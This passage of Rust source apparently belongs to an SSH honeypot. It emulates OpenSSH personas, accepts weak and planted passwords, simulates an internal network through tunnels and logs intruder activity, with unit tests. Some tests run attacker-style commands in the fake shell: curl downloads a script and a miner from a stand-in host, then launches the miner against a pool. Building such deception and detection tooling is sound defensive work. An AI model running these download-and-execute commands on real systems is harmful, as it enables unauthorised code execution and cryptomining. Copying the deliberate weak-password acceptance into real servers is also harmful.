            let decoys = server.extras.decoys.clone().expect("checked above");
            let settings = crate::services::web::WebSettings::for_decoy(
                server.events.clone(),
                server.hostname.clone(),
                server.web_server,
                decoys,
                crate::services::web::Mode::Vault(host.name.clone()),
                server.extras.clone(),
            );
            let _ = tokio::time::timeout(
                TUNNEL_LIFETIME * 10,
                crate::services::web::handle_connection(stream, peer, settings, false, None),
            )
            .await;
        }
        _ => {
            let _ = tokio::time::timeout(TUNNEL_LIFETIME, async {
                stream
                    .write_all(network.banner(&host, port).as_bytes())
                    .await?;
                let mut input = [0u8; 4096];
                let length = stream.read(&mut input).await?;
                stream
                    .write_all(network.reply(&host, port, &input[..length]).as_bytes())
                    .await?;
                stream.shutdown().await
            })
            .await;
        }
    }
}

impl Server for SshServer {
    type Handler = SshSession;

    fn new_client(&mut self, peer: Option<SocketAddr>) -> Self::Handler {
        SshSession::new(self, peer, None)
    }

    fn handle_session_error(&mut self, error: <Self::Handler as Handler>::Error) {
        log::debug!("SSH session ended: {error}");
    }
}

impl SshServer {
    fn new_client_with_local(
        &mut self,
        peer: Option<SocketAddr>,
        local: Option<IpAddr>,
    ) -> SshSession {
        SshSession::new(self, peer, local)
    }
}

impl Handler for SshSession {
    type Error = russh::Error;

    async fn auth_none(&mut self, _user: &str) -> Result<Auth, Self::Error> {
        Ok(openssh_reject())
    }

    async fn auth_password(&mut self, user: &str, password: &str) -> Result<Auth, Self::Error> {
        // Root does not log in to the internal hosts: it is earned there.
        let root_blocked =
            user == "root" && self.server.internal.is_some() && self.extras.trail.is_some();
        let ip = self
            .peer_address
            .map_or(IpAddr::V4(std::net::Ipv4Addr::UNSPECIFIED), |peer| {
                peer.ip()
            });
        let decision = if root_blocked {
            PasswordDecision::default()
        } else {
            ssh_password_accepted(
                self.server.spray.as_ref(),
                self.server.logins.as_ref(),
                ip,
                user,
                password,
            )
        };
        let accepted = decision.accepted;
        let detail = format!("password={password} accepted={accepted}");
        let fields = Map::from_iter([
            ("password".to_string(), Value::String(password.to_string())),
            ("accepted".to_string(), Value::Bool(accepted)),
            (
                "planted_password".to_string(),
                Value::Bool(decision.planted_password),
            ),
            (
                "planted_reuse".to_string(),
                Value::Bool(decision.planted_reuse),
            ),
            (
                "planted_for".to_string(),
                decision
                    .planted_for
                    .map_or(Value::Null, |source| Value::from(source.to_string())),
            ),
        ]);
        self.events.record_with(
            "auth_password",
            &self.peer,
            Some(user),
            Some(&detail),
            fields,
        );
        if accepted {
            self.username = Some(user.to_string());
            Ok(Auth::Accept)
        } else {
            ssh_auth_rejection_delay(user).await;
            Ok(openssh_reject())
        }
    }

    async fn auth_publickey_offered(
        &mut self,
        user: &str,
        offer: russh::server::PublicKeyOffer<'_>,
    ) -> Result<Auth, Self::Error> {
        let fingerprint = offer.public_key.fingerprint(HashAlg::Sha256).to_string();
        let fields = Map::from_iter([
            (
                "fingerprint".to_string(),
                Value::String(fingerprint.clone()),
            ),
            (
                "key_algorithm".to_string(),
                Value::String(offer.public_key.algorithm().to_string()),
            ),
            ("accepted".to_string(), Value::Bool(false)),
        ]);
        self.events.record_with(
            "auth_publickey",
            &self.peer,
            Some(user),
            Some(&fingerprint),
            fields,
        );
        ssh_user_specific_rejection_delay(user).await;
        Ok(openssh_reject())
    }

    async fn auth_publickey(
        &mut self,
        _user: &str,
        _key: VerifiedPublicKey<'_>,
    ) -> Result<Auth, Self::Error> {
        Ok(openssh_reject())
    }

    async fn auth_keyboard_interactive<'a>(
        &'a mut self,
        user: &str,
        _submethods: &str,
        _response: Option<russh::server::Response<'a>>,
    ) -> Result<Auth, Self::Error> {
        ssh_user_specific_rejection_delay(user).await;
        Ok(openssh_reject())
    }

    async fn channel_open_session(
        &mut self,
        channel: Channel<Msg>,
        reply: ChannelOpenHandle,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.shells.insert(
            channel.id(),
            new_shell(
                self.username.as_deref(),
                &self.hostname,
                self.web_server,
                self.injection.as_ref(),
                self.peer_address,
                self.local_address,
                &self.extras,
                self.server.internal.as_ref(),
            ),
        );
        let _ = reply.accept().await;
        Ok(())
    }

    async fn pty_request(
        &mut self,
        channel: ChannelId,
        _term: &str,
        _col_width: u32,
        _row_height: u32,
        _pix_width: u32,
        _pix_height: u32,
        _modes: &[(russh::Pty, u32)],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        session.channel_success(channel)?;
        Ok(())
    }

    async fn shell_request(
        &mut self,
        channel: ChannelId,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        let shell = self.ensure_shell(channel);
        let greeting = shell.greeting();
        if let Some(injected) = shell.take_motd_injection() {
            self.events.record_with(
                "ssh_injection_served",
                &self.peer,
                self.username.as_deref(),
                None,
                Map::from_iter(injected.fields()),
            );
        }
        session.channel_success(channel)?;
        self.record_session_bytes(channel, false, greeting.as_bytes())
            .await;
        session.data(channel, greeting.into_bytes())?;
        Ok(())
    }

    async fn exec_request(
        &mut self,
        channel: ChannelId,
        data: &[u8],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        let command = String::from_utf8_lossy(data).trim().to_string();
        self.record_session_bytes(channel, true, format!("{command}\n").as_bytes())
            .await;
        let tokens: Vec<_> = command.split_whitespace().collect();
        if tokens.first() == Some(&"scp")
            && let Some(target_index) = tokens.iter().position(|token| *token == "-t")
            && let Some(target) = tokens.get(target_index + 1)
        {
            let root = self.ensure_shell(channel).transfer_resolve(target);
            self.scp.insert(channel, ScpSession::new(root));
            session.channel_success(channel)?;
            session.data(channel, vec![0])?;
            return Ok(());
        }
        let result = self.ensure_shell(channel).run_line(&command);
        self.record_executed_commands(channel, "exec");
        session.channel_success(channel)?;
        self.hold_shell_output(channel).await;
        if !result.text.is_empty() {
            self.record_session_bytes(channel, false, result.text.as_bytes())
                .await;
            session.data(channel, result.text.into_bytes())?;
        }
        session.exit_status_request(channel, result.status)?;
        session.close(channel)?;
        Ok(())
    }

    async fn data(
        &mut self,
        channel: ChannelId,
        data: &[u8],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        if self.tunnel_channels.contains(&channel) {
            return Ok(());
        }
        if self.sftp.contains_key(&channel) {
            self.ensure_shell(channel);
            let (response, uploads) = {
                let (shells, sftp_channels) = (&mut self.shells, &mut self.sftp);
                let Some(shell) = shells.get_mut(&channel) else {
                    return Ok(());
                };
                let Some(sftp) = sftp_channels.get_mut(&channel) else {
                    return Ok(());
                };
                let response = sftp.feed(data, shell).unwrap_or_else(|error| {
                    log::debug!("SFTP channel {channel:?} rejected malformed packet: {error}");
                    Vec::new()
                });
                self.sftp_delay = sftp.take_delay();
                for path in sftp.take_loot_opened() {
                    self.events.record_with(
                        "ssh_loot_transfer",
                        &self.peer,
                        self.username.as_deref(),
                        Some(&path),
                        Map::from_iter([("path".to_string(), Value::from(path.as_str()))]),
                    );
                }
                (response, sftp.take_uploads())
            };
            record_uploads(
                &self.events,
                &self.peer,
                self.username.as_deref(),
                &format!("{channel:?}"),
                uploads,
            );
            let delay = std::mem::take(&mut self.sftp_delay);
            if !delay.is_zero() && !cfg!(any(test, feature = "fuzzing")) {
                tokio::time::sleep(delay.min(MAX_SFTP_DELAY)).await;
            }
            if !response.is_empty() {
                session.data(channel, response)?;
            }
            return Ok(());
        }
        if self.scp.contains_key(&channel) {
            self.ensure_shell(channel);
            let (response, uploads) = {
                let (shells, scp_channels) = (&mut self.shells, &mut self.scp);
                let Some(shell) = shells.get_mut(&channel) else {
                    return Ok(());
                };
                let Some(scp) = scp_channels.get_mut(&channel) else {
                    return Ok(());
                };
                let response = scp.feed(data, shell).unwrap_or_else(|error| {
                    log::debug!("SCP channel {channel:?} rejected malformed packet: {error}");
                    Vec::new()
                });
                (response, scp.take_uploads())
            };
            record_uploads(
                &self.events,
                &self.peer,
                self.username.as_deref(),
                &format!("{channel:?}"),
                uploads,
            );
            if !response.is_empty() {
                session.data(channel, response)?;
            }
            return Ok(());
        }
        self.record_session_bytes(channel, true, data).await;
        let (response, ended) = self.ensure_shell(channel).handle_input(data);
        self.record_executed_commands(channel, "interactive");
        self.hold_shell_output(channel).await;
        if !response.is_empty() {
            self.record_session_bytes(channel, false, &response).await;
            session.data(channel, response)?;
        }
        if ended {
            session.exit_status_request(channel, 0)?;
            session.close(channel)?;
        }
        Ok(())
    }

    async fn subsystem_request(
        &mut self,
        channel: ChannelId,
        name: &str,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        if name != "sftp" {
            session.channel_failure(channel)?;
            return Ok(());
        }
        self.sftp.insert(channel, SftpSession::default());
        session.channel_success(channel)?;
        Ok(())
    }

    async fn channel_open_direct_tcpip(
        &mut self,
        channel: Channel<Msg>,
        host_to_connect: &str,
        port_to_connect: u32,
        originator_address: &str,
        originator_port: u32,
        reply: ChannelOpenHandle,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        // A tunnel reaches the hosts of the made-up network and nothing
        // else; from one of those hosts it reaches nothing at all.
        let network = self
            .extras
            .network
            .clone()
            .filter(|_| self.server.internal.is_none());
        let host = network
            .as_ref()
            .and_then(|network| network.resolve(host_to_connect));
        let port = u16::try_from(port_to_connect).unwrap_or(0);
        let open = match (&network, &host) {
            (Some(network), Some(host)) => network.open_ports(host).contains(&port),
            _ => false,
        };
        record_port_forward(
            &self.events,
            &self.peer,
            self.username.as_deref(),
            PortForwardEvent {
                target_host: host_to_connect,
                target_port: port_to_connect,
                originator_address,
                originator_port,
                channel: &format!("{:?}", channel.id()),
                internal: host.as_ref().map(|host| (host.name.as_str(), open)),
            },
        );
        let (Some(network), Some(host)) = (network, host) else {
            reply
                .reject(ChannelOpenFailure::AdministrativelyProhibited)
                .await;
            return Ok(());
        };
        let Ok(permit) = self.tunnels.clone().try_acquire_owned() else {
            reply.reject(ChannelOpenFailure::ResourceShortage).await;
            return Ok(());
        };
        if self.tunnel_channels.len() >= 4096 {
            self.tunnel_channels.clear();
        }
        self.tunnel_channels.insert(channel.id());
        let server = self.server.clone();
        let peer = self.peer_address;
        let wait = network.latency(&host) / 8;
        tokio::spawn(async move {
            let _permit = permit;
            if !cfg!(any(test, feature = "fuzzing")) {
                tokio::time::sleep(wait).await;
            }
            if !open {
                reply.reject(ChannelOpenFailure::ConnectFailed).await;
                return;
            }
            let _ = reply.accept().await;
            serve_tunnel(server, network, host, port, peer, channel).await;
        });
        Ok(())
    }

    async fn tcpip_forward(
        &mut self,
        address: &str,
        port: &mut u32,
        _session: &mut Session,
    ) -> Result<bool, Self::Error> {
        self.events.record_with(
            "ssh_remote_forward",
            &self.peer,
            self.username.as_deref(),
            Some(&format!("{address}:{port}")),
            Map::from_iter([
                ("address".into(), Value::String(address.into())),
                ("port".into(), Value::from(*port)),
            ]),
        );
        Ok(false)
    }

    async fn window_change_request(
        &mut self,
        channel: ChannelId,
        _col_width: u32,
        _row_height: u32,
        _pix_width: u32,
        _pix_height: u32,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        session.channel_success(channel)?;
        Ok(())
    }

    async fn channel_close(
        &mut self,
        channel: ChannelId,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.shells.remove(&channel);
        self.sftp.remove(&channel);
        self.scp.remove(&channel);
        self.recordings.remove(&channel);
        // A tunnel closing is not the session ending.
        if !self.tunnel_channels.remove(&channel) && self.shells.is_empty() {
            self.log_disconnect();
        }
        Ok(())
    }
}

impl Drop for SshSession {
    fn drop(&mut self) {
        self.log_disconnect();
    }
}

#[cfg(test)]
mod tests {
    use super::{
        SPRAY_THRESHOLD, SprayTracker, algorithm_family_name, configure_openssh_auth_methods,
        openssh_preferred, openssh_reject, preferred_for, record_executed_command,
        record_port_forward, record_uploads, ssh_password_accepted, user_specific_delay,
    };
    use crate::config::{LogFormat, WebServer};
    use crate::events::EventLogger;
    use crate::persona::Persona;
    use crate::shell::Shell;
    use russh::server::Auth;
    use serde_json::Value;
    use std::collections::HashMap;
    use std::net::IpAddr;
    use std::sync::Mutex;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::time::Duration;

    static NEXT_EVENT_FILE: AtomicUsize = AtomicUsize::new(0);

    fn names<T: AsRef<str>>(items: &[T]) -> Vec<String> {
        items.iter().map(|item| item.as_ref().to_string()).collect()
    }

    #[test]
    fn openssh_preferences_match_the_supported_server_order() {
        let preferred = openssh_preferred();
        assert_eq!(
            names(preferred.kex.as_ref()),
            [
                "curve25519-sha256",
                "curve25519-sha256@libssh.org",
                "ecdh-sha2-nistp256",
                "ecdh-sha2-nistp384",
                "ecdh-sha2-nistp521",
                "diffie-hellman-group-exchange-sha256",
                "diffie-hellman-group16-sha512",
                "diffie-hellman-group18-sha512",
                "diffie-hellman-group14-sha256",
                "ext-info-s",
                "kex-strict-s-v00@openssh.com",
            ]
        );
        assert_eq!(
            names(preferred.key.as_ref()),
            [
                "rsa-sha2-512",
                "rsa-sha2-256",
                "ecdsa-sha2-nistp256",
                "ssh-ed25519",
            ]
        );
        assert_eq!(
            names(preferred.cipher.as_ref()),
            [
                "chacha20-poly1305@openssh.com",
                "aes128-ctr",
                "aes192-ctr",
                "aes256-ctr",
                "aes128-gcm@openssh.com",
                "aes256-gcm@openssh.com",
            ]
        );
        assert_eq!(
            names(preferred.mac.as_ref()),
            [
                "hmac-sha2-256-etm@openssh.com",
                "hmac-sha2-512-etm@openssh.com",
                "hmac-sha1-etm@openssh.com",
                "hmac-sha2-256",
                "hmac-sha2-512",
                "hmac-sha1",
            ]
        );
        assert_eq!(
            names(preferred.compression.as_ref()),
            ["none", "zlib@openssh.com"]
        );

        assert!(preferred.kex.iter().all(|name| {
            let name: &str = name.as_ref();
            matches!(name, "ext-info-s" | "kex-strict-s-v00@openssh.com")
                || russh::kex::Name::try_from(name).is_ok()
        }));
        assert!(
            preferred
                .cipher
                .iter()
                .all(|name| russh::cipher::Name::try_from(name.as_ref()).is_ok())
        );
        assert!(
            preferred
                .mac
                .iter()
                .all(|name| russh::mac::Name::try_from(name.as_ref()).is_ok())
        );
        assert!(
            preferred
                .compression
                .iter()
                .all(|name| russh::compression::Name::try_from(name.as_ref()).is_ok())
        );
    }

    fn persona_with_ssh(os_id: &str, ssh_version: &str) -> Persona {
        Persona {
            os_id: os_id.into(),
            ssh_banner: format!("SSH-2.0-{ssh_version}"),
            ..Persona::default()
        }
    }

    fn assert_algorithms_supported(preferred: &russh::Preferred) {
        assert!(preferred.kex.iter().all(|name| {
            let name: &str = name.as_ref();
            matches!(name, "ext-info-s" | "kex-strict-s-v00@openssh.com")
                || russh::kex::Name::try_from(name).is_ok()
        }));
        assert!(
            preferred
                .cipher
                .iter()
                .all(|name| russh::cipher::Name::try_from(name.as_ref()).is_ok())
        );
        assert!(
            preferred
                .mac
                .iter()
                .all(|name| russh::mac::Name::try_from(name.as_ref()).is_ok())
        );
        assert!(
            preferred
                .compression
                .iter()
                .all(|name| { russh::compression::Name::try_from(name.as_ref()).is_ok() })
        );
    }

    #[test]
    fn every_persona_algorithm_family_advertises_only_russh_supported_algorithms() {
        let profiles = [
            ("default", Persona::default()),
            ("ubuntu-22.04", persona_with_ssh("ubuntu", "OpenSSH_8.9p1")),
            ("debian-12", persona_with_ssh("debian", "OpenSSH_9.2p1")),
            ("debian-11", persona_with_ssh("debian", "OpenSSH_8.4p1")),
            ("debian-10", persona_with_ssh("debian", "OpenSSH_7.9p1")),
            ("rhel-9", persona_with_ssh("rhel", "OpenSSH_8.7p1")),
            ("rhel-8", persona_with_ssh("rhel", "OpenSSH_8.0p1")),
            ("arch", persona_with_ssh("arch", "OpenSSH_10.0p1")),
            ("centos-7", persona_with_ssh("centos", "OpenSSH_7.4p1")),
            ("routeros", persona_with_ssh("routeros", "ROSSSH")),
        ];

        for (profile, persona) in profiles {
            assert_algorithms_supported(&preferred_for(&persona));
            assert!(!algorithm_family_name(&persona).is_empty(), "{profile}");
        }
    }

    #[test]
    fn persona_algorithm_families_match_their_server_fingerprints() {
        let default = Persona::default();
        let preferred = preferred_for(&default);
        let modern = openssh_preferred();
        assert_eq!(names(preferred.kex.as_ref()), names(modern.kex.as_ref()));
        assert_eq!(names(preferred.key.as_ref()), names(modern.key.as_ref()));
        assert_eq!(
            names(preferred.cipher.as_ref()),
            names(modern.cipher.as_ref())
        );
        assert_eq!(names(preferred.mac.as_ref()), names(modern.mac.as_ref()));
        assert_eq!(
            names(preferred.compression.as_ref()),
            names(modern.compression.as_ref())
        );
        assert_eq!(algorithm_family_name(&default), "openssh-modern");

        let debian11 = preferred_for(&persona_with_ssh("debian", "OpenSSH_8.4p1"));
        let debian11_kex = names(debian11.kex.as_ref());
        assert!(debian11_kex.contains(&"kex-strict-s-v00@openssh.com".to_string()));
        assert!(!debian11_kex.contains(&"ext-info-s".to_string()));
        assert!(names(debian11.key.as_ref()).contains(&"ssh-rsa".to_string()));

        let debian10 = preferred_for(&persona_with_ssh("debian", "OpenSSH_7.9p1"));
        assert!(names(debian10.key.as_ref()).contains(&"ssh-rsa".to_string()));

        let rhel9 = preferred_for(&persona_with_ssh("rhel", "OpenSSH_8.7p1"));
        assert!(!names(rhel9.key.as_ref()).contains(&"ssh-rsa".to_string()));
        assert!(names(rhel9.kex.as_ref()).contains(&"kex-strict-s-v00@openssh.com".to_string()));

        let arch = preferred_for(&persona_with_ssh("arch", "OpenSSH_10.0p1"));
        let arch_kex = names(arch.kex.as_ref());
        assert_eq!(
            arch_kex.first().map(String::as_str),
            Some("mlkem768x25519-sha256")
        );
        assert!(
            !arch_kex
                .iter()
                .any(|name| name.starts_with("diffie-hellman-"))
        );
        assert!(arch_kex.contains(&"ext-info-s".to_string()));

        for persona in [
            persona_with_ssh("centos", "OpenSSH_7.4p1"),
            persona_with_ssh("routeros", "ROSSSH"),
        ] {
            let preferred = preferred_for(&persona);
            let kex = names(preferred.kex.as_ref());
            assert!(!kex.contains(&"ext-info-s".to_string()));
            assert!(!kex.contains(&"kex-strict-s-v00@openssh.com".to_string()));
            assert!(kex.iter().any(|name| name.ends_with("-sha1")));
            assert!(names(preferred.key.as_ref()).contains(&"ssh-rsa".to_string()));
        }
    }

    #[test]
    fn unknown_or_unparseable_personas_fall_back_to_modern_ssh_algorithms() {
        for persona in [
            persona_with_ssh("unknown", "OpenSSH_7.4p1"),
            persona_with_ssh("centos", "not-an-openssh-version"),
        ] {
            assert_eq!(algorithm_family_name(&persona), "openssh-modern");
            let preferred = preferred_for(&persona);
            let modern = openssh_preferred();
            assert_eq!(names(preferred.kex.as_ref()), names(modern.kex.as_ref()));
            assert_eq!(names(preferred.key.as_ref()), names(modern.key.as_ref()));
        }
    }

    #[test]
    fn ssh_auth_methods_match_openssh_password_authentication() {
        let mut config = russh::server::Config::default();
        configure_openssh_auth_methods(&mut config);
        let methods = config.methods.iter().map(String::from).collect::<Vec<_>>();

        assert_eq!(methods, ["publickey", "password"]);
    }

    #[test]
    fn ssh_auth_rejections_keep_both_supported_methods() {
        let mut config = russh::server::Config::default();
        configure_openssh_auth_methods(&mut config);
        let expected = Auth::Reject {
            proceed_with_methods: Some(config.methods),
            partial_success: false,
        };

        assert_eq!(openssh_reject(), expected);
    }

    #[test]
    fn ssh_user_specific_delay_is_stable_and_bounded() {
        let delay = user_specific_delay("root");

        assert_eq!(delay, user_specific_delay("root"));
        assert!(delay >= Duration::from_millis(5));
        assert!(delay < Duration::from_micros(9_300));
    }

    #[test]
    fn ssh_rejects_common_passwords_after_the_spray_threshold() {
        let tracker = Mutex::new(SprayTracker::default());
        let logins = Mutex::new(HashMap::new());
        let ip = "203.0.113.1".parse::<IpAddr>().unwrap();
        for _ in 0..10 {
            assert!(!ssh_password_accepted(&tracker, &logins, ip, "root", "password1").accepted);
        }
    }

    #[test]
    fn ssh_accepts_a_weak_password() {
        let tracker = Mutex::new(SprayTracker::default());
        let logins = Mutex::new(HashMap::new());
        let ip = "203.0.113.1".parse::<IpAddr>().unwrap();
        assert!(ssh_password_accepted(&tracker, &logins, ip, "root", "ubuntu").accepted);
    }

    #[test]
    fn ssh_login_keeps_one_password_per_address_and_username() {
        let tracker = Mutex::new(SprayTracker::default());
        let logins = Mutex::new(HashMap::new());
        let ip = "203.0.113.1".parse::<IpAddr>().unwrap();
        assert!(ssh_password_accepted(&tracker, &logins, ip, "root", "123456").accepted);
        assert!(!ssh_password_accepted(&tracker, &logins, ip, "root", "password").accepted);
        assert!(ssh_password_accepted(&tracker, &logins, ip, "root", "123456").accepted);
    }

    #[test]
    fn ssh_login_passwords_are_independent_by_address_and_username() {
        let tracker = Mutex::new(SprayTracker::default());
        let logins = Mutex::new(HashMap::new());
        let ip = "203.0.113.1".parse::<IpAddr>().unwrap();
        let other_ip = "203.0.113.2".parse::<IpAddr>().unwrap();
        assert!(ssh_password_accepted(&tracker, &logins, ip, "root", "123456").accepted);
        assert!(ssh_password_accepted(&tracker, &logins, other_ip, "root", "password").accepted);
        assert!(ssh_password_accepted(&tracker, &logins, ip, "ubuntu", "password").accepted);
    }

    #[test]
    fn ssh_plants_one_unusual_password_and_flags_cross_source_reuse() {
        let tracker = Mutex::new(SprayTracker::default());
        let logins = Mutex::new(HashMap::new());
        let source = "203.0.113.1".parse::<IpAddr>().unwrap();
        let other_source = "203.0.113.2".parse::<IpAddr>().unwrap();
        let planted = "Operator-Seed-7";
        for _ in 1..SPRAY_THRESHOLD {
            assert!(!ssh_password_accepted(&tracker, &logins, source, "root", planted).accepted);
        }
        let issued = ssh_password_accepted(&tracker, &logins, source, "root", planted);
        assert!(issued.accepted);
        assert!(issued.planted_password);
        assert!(
            !ssh_password_accepted(&tracker, &logins, source, "root", "Different-Seed-9").accepted
        );

        let reuse = ssh_password_accepted(&tracker, &logins, other_source, "root", planted);
        assert!(reuse.accepted);
        assert!(reuse.planted_reuse);
        assert_eq!(reuse.planted_for, Some(source));
    }

    #[test]
    fn ssh_rejects_weak_passwords_once_the_spray_threshold_is_reached() {
        let tracker = Mutex::new(SprayTracker::default());
        let logins = Mutex::new(HashMap::new());
        let source = "203.0.113.3".parse::<IpAddr>().unwrap();
        for _ in 1..SPRAY_THRESHOLD {
            assert!(
                !ssh_password_accepted(&tracker, &logins, source, "root", "wrong-password")
                    .accepted
            );
        }
        assert!(!ssh_password_accepted(&tracker, &logins, source, "root", "123456").accepted);
    }

    #[test]
    fn download_requests_emit_structured_ssh_download_events() {
        let path = std::env::temp_dir().join(format!(
            "owl-ssh-download-{}-{}.jsonl",
            std::process::id(),
            NEXT_EVENT_FILE.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = std::fs::remove_file(&path);
        let events =
            EventLogger::new(Some(&path), LogFormat::Vector, "sensor".into(), None, None).unwrap();
        let mut shell = Shell::new_with_web_server("root", "sensor", WebServer::Nginx);
        let _ = shell.run_line(
            "curl -s -A agent/1.0 -o /tmp/agent.sh https://downloads.example.test/agent.sh",
        );
        let _ = shell.run_line("curl -s -o /tmp/miner https://downloads.example.test/miner");
        let _ = shell.run_line("/tmp/miner --pool pool.example:3333");
        for command in shell.take_executed() {
            record_executed_command(
                &events,
                "203.0.113.8:2222",
                Some("root"),
                "exec",
                "ChannelId(1)",
                command,
            );
        }

        let contents = std::fs::read_to_string(&path).unwrap();
        let events: Vec<Value> = contents
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        let download = events
            .iter()
            .find(|event| event["event_type"] == "ssh_download")
            .expect("a download event is recorded");
        assert_eq!(download["url"], "https://downloads.example.test/agent.sh");
        assert_eq!(download["download_tool"], "curl");
        assert_eq!(download["url_host"], "downloads.example.test");
        assert_eq!(download["output_path"], "/tmp/agent.sh");
        assert_eq!(download["user_agent"], "agent/1.0");
        assert_eq!(download["channel"], "ChannelId(1)");
        assert_eq!(download["cwd"], "/root");
        let command = events
            .iter()
            .find(|event| event["event_type"] == "ssh_command")
            .expect("the shell command is recorded");
        assert_eq!(command["command_mode"], "exec");
        let attempt = events
            .iter()
            .find(|event| event["event_type"] == "ssh_exec_attempt")
            .expect("an executable launch is recorded");
        assert_eq!(attempt["path"], "/tmp/miner");
        assert_eq!(attempt["args"][0], "--pool");
        assert_eq!(
            attempt["download_url"],
            "https://downloads.example.test/miner"
        );
        assert_eq!(attempt["channel"], "ChannelId(1)");
        let _ = std::fs::remove_file(path);
    }

    #[test]
    fn upload_and_forward_events_include_hash_and_requested_target() {
        let path = std::env::temp_dir().join(format!(
            "owl-ssh-upload-{}-{}.jsonl",
            std::process::id(),
            NEXT_EVENT_FILE.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = std::fs::remove_file(&path);
        let events =
            EventLogger::new(Some(&path), LogFormat::Vector, "sensor".into(), None, None).unwrap();
        record_uploads(
            &events,
            "203.0.113.8:2222",
            Some("root"),
            "ChannelId(1)",
            vec![crate::services::ssh::sftp::Upload {
                path: "/home/root/miner".into(),
                size_bytes: 10,
                sha256: "a".repeat(64),
                method: "sftp",
            }],
        );
        record_port_forward(
            &events,
            "203.0.113.8:2222",
            Some("root"),
            super::PortForwardEvent {
                target_host: "pool.example.test",
                target_port: 3333,
                originator_address: "203.0.113.8",
                originator_port: 49152,
                channel: "ChannelId(2)",
                internal: None,
            },
        );
        let contents = std::fs::read_to_string(&path).unwrap();
        let events: Vec<Value> = contents
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        let upload = events
            .iter()
            .find(|event| event["event_type"] == "ssh_upload")
            .unwrap();
        assert_eq!(upload["size_bytes"], 10);
        assert_eq!(upload["sha256"].as_str().unwrap().len(), 64);
        assert_eq!(upload["method"], "sftp");
        let forward = events
            .iter()
            .find(|event| event["event_type"] == "ssh_port_forward")
            .unwrap();
        assert_eq!(forward["target_host"], "pool.example.test");
        assert_eq!(forward["target_port"], 3333);
        assert_eq!(forward["originator_port"], 49152);
        let _ = std::fs::remove_file(path);
    }
}
